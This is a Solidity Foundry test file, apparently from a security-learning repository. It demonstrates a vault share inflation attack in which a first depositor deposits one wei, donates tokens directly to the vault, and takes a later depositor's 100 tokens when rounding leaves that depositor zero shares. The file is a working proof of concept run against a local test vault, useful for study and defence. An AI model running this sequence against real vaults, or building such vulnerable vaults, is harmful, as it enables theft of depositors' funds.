// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import "../../src/common/ERC20.sol";
import "../../src/common/IERC20.sol";
import "../../src/vault_inflation_attack/Vault.sol";
import "forge-std/Test.sol";
import "forge-std/console.sol";

contract Vault_Test is Test{

    ERC20 token;
    Vault vault;

    address user0;
    address user1;

    constructor(){

        token=new ERC20("MyToken","MK",18);
        vault=new Vault(address(token));
        user0=address(1);
        user1=address(2);

        //
        token.mint(user0,200 ether);
        token.mint(user1,200 ether);

        vm.prank(user0);
        token.approve(address(vault),UINT256_MAX);
        vm.prank(user1);
        token.approve(address(vault),UINT256_MAX);

    }

    // User 0 deposits 1
    // User 0 transfer 100 * 1e18
    //  User 1 deposits 100 * 1e18
    //  User 0 withdraws all 200 * 1e18 + 1
    function test_inflation() public{
        // User 0 deposits 1
        vm.prank(user0);
        vault.deposit(1);
        print();
        // User 0 transfer 100 * 1e18
        vm.prank(user0);
        token.transfer(address(vault),100 ether);
        print();
        //  User 1 deposits 100 * 1e18
        vm.prank(user1);
        vault.deposit(100 ether);
        print();
        //  User 0 withdraws all 200 * 1e18 + 1
        vm.prank(user0);
        vault.withdraw(1);
        print();

        vm.assertEq(token.balanceOf(user0),300 ether);
        vm.assertEq(vault.balanceOf(user1),0);

    }

    function print() view private{
        console.log("======print result======");
        //user0 balance
        console.log("user0 balance=>",token.balanceOf(user0));
        //user1 balance
        console.log("user1 balance=>",token.balanceOf(user1));
        //user0 share
        console.log("user0 share=>",vault.balanceOf(user0));
        //user1 share
        console.log("user1 share=>",vault.balanceOf(user1));
        //vault share
        console.log("vault share=>",vault.totalSupply());
    }



}
